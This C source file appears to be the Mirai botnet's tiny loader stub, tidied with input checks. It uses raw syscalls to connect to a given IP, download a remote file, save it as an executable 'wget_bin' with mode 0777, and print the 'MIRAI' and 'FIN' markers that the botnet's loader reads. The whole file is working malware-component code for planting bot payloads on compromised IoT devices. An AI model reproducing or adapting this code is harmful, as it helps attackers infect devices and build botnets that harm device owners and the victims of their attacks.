#include <sys/types.h>
#include <sys/syscall.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

long syscall(long number, ...);

#define EXEC_MSG            "MIRAI\n"
#define EXEC_MSG_LEN        (sizeof(EXEC_MSG) - 1)
#define DOWNLOAD_MSG        "FIN\n"
#define DOWNLOAD_MSG_LEN    (sizeof(DOWNLOAD_MSG) - 1)

#define STDIN   0
#define STDOUT  1
#define STDERR  2
#define MAX_HEADER_BYTES 8192

#if defined(__BYTE_ORDER__) && defined(__ORDER_BIG_ENDIAN__)
#if __BYTE_ORDER__ == __ORDER_BIG_ENDIAN__
#define WGET_BIG_ENDIAN 1
#endif
#elif defined(BYTE_ORDER) && defined(BIG_ENDIAN)
#if BYTE_ORDER == BIG_ENDIAN
#define WGET_BIG_ENDIAN 1
#endif
#else
#error "Fix byteorder"
#endif

#ifdef __ARM_EABI__
#define SCN(n) ((n) & 0xfffff)
#else
#define SCN(n) (n)
#endif

static int xsocket(int domain, int type, int protocol);
static int xwrite(int fd, const void *buf, int len);
static int xread(int fd, void *buf, int len);
static int xconnect(int fd, struct sockaddr_in *addr, int len);
static int xopen(const char *path, int flags, int mode);
static int xclose(int fd);
static void x__exit(int code) __attribute__((noreturn));

#define socket xsocket
#define write xwrite
#define read xread
#define connect xconnect
#define open xopen
#define close xclose
#define __exit x__exit

static uint16_t htons16(uint16_t value)
{
#ifdef WGET_BIG_ENDIAN
    return value;
#else
    return (uint16_t)((value >> 8) | (value << 8));
#endif
}

static int write_full(int fd, const void *buf, int len)
{
    const char *ptr = (const char *)buf;

    while (len > 0)
    {
        int ret = write(fd, ptr, len);
        if (ret <= 0)
            return -1;
        ptr += ret;
        len -= ret;
    }
    return 0;
}

static int valid_header_part(const char *s)
{
    if (s == NULL || *s == '\0')
        return 0;
    for (; *s != '\0'; s++)
    {
        unsigned char c = (unsigned char)*s;
        if (c <= 0x20 || c == 0x7f)
            return 0;
    }
    return 1;
}

static int parse_port(const char *s, uint16_t *out)
{
    unsigned long value = 0;

    if (s == NULL || *s == '\0')
        return 0;
    for (; *s != '\0'; s++)
    {
        if (*s < '0' || *s > '9')
            return 0;
        value = value * 10u + (unsigned long)(*s - '0');
        if (value > 65535u)
            return 0;
    }
    if (value == 0)
        return 0;
    *out = (uint16_t)value;
    return 1;
}

static int response_ok(const char *line)
{
    if (line[0] != 'H' || line[1] != 'T' || line[2] != 'T' || line[3] != 'P' ||
        line[4] != '/' || line[8] != ' ' || line[9] != '2' ||
        line[10] != '0' || line[11] != '0')
        return 0;
    return 1;
}

// wget ip_address remote_file host [port]
int main(int argc, char **args)
{
    char recvbuf[128];
    char first_line[64];
    struct sockaddr_in addr;
    struct in_addr parsed;
    int sfd = -1, ffd = -1, ret = 0;
    int header_bytes = 0, first_line_len = 0, first_line_done = 0;
    unsigned int header_parser = 0;
    uint16_t port = 80;
    static const char fetch_prefix[] = "GET ";
    static const char fetch_suffix[] = " HTTP/1.1\r\nHost: ";
    static const char request_end[] = "\r\nConnection: close\r\n\r\n";
    static const char usage[] = "Usage: wget <ip> <remote_file> <host> [port]\n";

    if ((argc != 4 && argc != 5) || !valid_header_part(args[1]) ||
        !valid_header_part(args[2]) || !valid_header_part(args[3]) ||
        (argc == 5 && !parse_port(args[4], &port)))
    {
        write(STDERR, usage, (int)(sizeof(usage) - 1));
        return 1;
    }
    if (inet_pton(AF_INET, args[1], &parsed) != 1)
    {
        write(STDERR, "Invalid IPv4 address\n", 20);
        return 1;
    }

    write(STDOUT, EXEC_MSG, (int)EXEC_MSG_LEN);

    addr.sin_family = AF_INET;
    addr.sin_port = htons16(port);
    addr.sin_addr.s_addr = parsed.s_addr;

    sfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sfd == -1)
        __exit(1);

    if (connect(sfd, &addr, sizeof(struct sockaddr_in)) == -1)
    {
        close(sfd);
        __exit(2);
    }

    if (write_full(sfd, fetch_prefix, (int)(sizeof(fetch_prefix) - 1)) != 0 ||
        write_full(sfd, args[2], (int)strlen(args[2])) != 0 ||
        write_full(sfd, fetch_suffix, (int)(sizeof(fetch_suffix) - 1)) != 0 ||
        write_full(sfd, args[3], (int)strlen(args[3])) != 0 ||
        write_full(sfd, request_end, (int)(sizeof(request_end) - 1)) != 0)
    {
        close(sfd);
        __exit(3);
    }

    while (header_parser != 0x0d0a0d0au)
    {
        char ch = 0;

        if (read(sfd, &ch, 1) != 1)
        {
            close(sfd);
            __exit(4);
        }
        if (++header_bytes > MAX_HEADER_BYTES)
        {
            close(sfd);
            __exit(4);
        }
        if (!first_line_done)
        {
            if (ch == '\n')
            {
                first_line[first_line_len] = '\0';
                first_line_done = 1;
            }
            else if (ch != '\r')
            {
                if (first_line_len >= (int)sizeof(first_line) - 1)
                {
                    close(sfd);
                    __exit(4);
                }
                first_line[first_line_len++] = ch;
            }
        }
        header_parser = (header_parser << 8) | (unsigned char)ch;
    }
    if (!first_line_done || first_line_len < 12 || !response_ok(first_line))
    {
        close(sfd);
        __exit(4);
    }

    ffd = open("wget_bin", O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (ffd == -1)
    {
        close(sfd);
        __exit(1);
    }

    for (;;)
    {
        ret = read(sfd, recvbuf, (int)sizeof(recvbuf));
        if (ret == 0)
            break;
        if (ret < 0 || write_full(ffd, recvbuf, ret) != 0)
        {
            close(sfd);
            close(ffd);
            __exit(6);
        }
    }

    close(sfd);
    if (close(ffd) < 0)
        __exit(6);
    write_full(STDOUT, DOWNLOAD_MSG, (int)DOWNLOAD_MSG_LEN);
    __exit(5);
}

static int xsocket(int domain, int type, int protocol)
{
#if !defined(__NR_socket)
    struct {
        int domain, type, protocol;
    } socketcall;

    socketcall.domain = domain;
    socketcall.type = type;
    socketcall.protocol = protocol;
    return syscall(SCN(SYS_socketcall), 1 /* SYS_SOCKET */, &socketcall);
#else
    return syscall(SCN(SYS_socket), domain, type, protocol);
#endif
}

static int xread(int fd, void *buf, int len)
{
    return syscall(SCN(SYS_read), fd, buf, len);
}

static int xwrite(int fd, const void *buf, int len)
{
    return syscall(SCN(SYS_write), fd, buf, len);
}

static int xconnect(int fd, struct sockaddr_in *addr, int len)
{
#if !defined(__NR_socket)
    struct {
        int fd;
        struct sockaddr_in *addr;
        int len;
    } socketcall;

    socketcall.fd = fd;
    socketcall.addr = addr;
    socketcall.len = len;
    return syscall(SCN(SYS_socketcall), 3 /* SYS_CONNECT */, &socketcall);
#else
    return syscall(SCN(SYS_connect), fd, addr, len);
#endif
}

static int xopen(const char *path, int flags, int mode)
{
    return syscall(SCN(SYS_open), path, flags, mode);
}

static int xclose(int fd)
{
    return syscall(SCN(SYS_close), fd);
}

static void x__exit(int code)
{
    syscall(SCN(SYS_exit), code);
    for (;;)
        ;
}
